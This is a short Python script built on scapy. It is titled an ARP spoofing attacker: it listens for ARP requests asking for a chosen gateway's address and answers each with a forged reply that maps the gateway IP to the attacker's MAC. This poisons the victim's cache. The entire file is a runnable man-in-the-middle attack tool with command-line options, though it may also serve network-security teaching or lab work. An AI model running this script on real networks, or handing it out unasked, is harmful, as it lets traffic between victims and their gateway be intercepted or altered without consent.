import argparse
from scapy.all import sniff, ARP, Ether, sendp, get_if_hwaddr
import logging

logging.basicConfig(level=logging.INFO, format="%(asctime)s - ATTACKER - %(levelname)s - %(message)s")

class ArpAttacker:
    def __init__(self, interface, router_ip):
        self.interface = interface
        self.router_ip = router_ip
        try:
            self.attacker_mac = get_if_hwaddr(interface)
        except Exception as e:
            logging.error(f"Could not get MAC for {interface}: {e}")
            self.attacker_mac = "Unknown"

    def arp_spoof(self, packet):
        # We only care about ARP requests (op == 1)
        if packet.haslayer(ARP) and packet[ARP].op == 1:
            requested_ip = packet[ARP].pdst
            
            # Check if the victim is asking for the router's MAC
            # This is our chance to jump in and lie to them!
            if requested_ip == self.router_ip:
                victim_ip = packet[ARP].psrc
                victim_mac = packet[ARP].hwsrc

                logging.info(f"Target {victim_ip} is asking for router {self.router_ip} MAC")

                # Build the fake ARP reply
                # We tell the victim that the router's IP belongs to our (attacker's) MAC address
                spoof_reply = Ether(dst=victim_mac) / ARP(
                    op=2,                  
                    psrc=self.router_ip,        
                    hwsrc=self.attacker_mac,    
                    pdst=victim_ip,
                    hwdst=victim_mac
                )

                # Send it out and cross our fingers!
                sendp(spoof_reply, iface=self.interface, verbose=False)
                logging.info(f"Poisoned {victim_ip}'s cache: {self.router_ip} is-at {self.attacker_mac}")

    def start(self):
        logging.info(f"Attacker MAC: {self.attacker_mac}")
        logging.info(f"Pretending to be router: {self.router_ip}")
        logging.info("Waiting for ARP requests...\n")
        sniff(filter="arp", prn=self.arp_spoof, iface=self.interface)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="ARP Spoof Attacker")
    parser.add_argument("-i", "--interface", required=True, help="Network interface")
    parser.add_argument("-g", "--gateway", required=True, help="Gateway IP to impersonate")
    args = parser.parse_args()

    attacker = ArpAttacker(args.interface, args.gateway)
    attacker.start()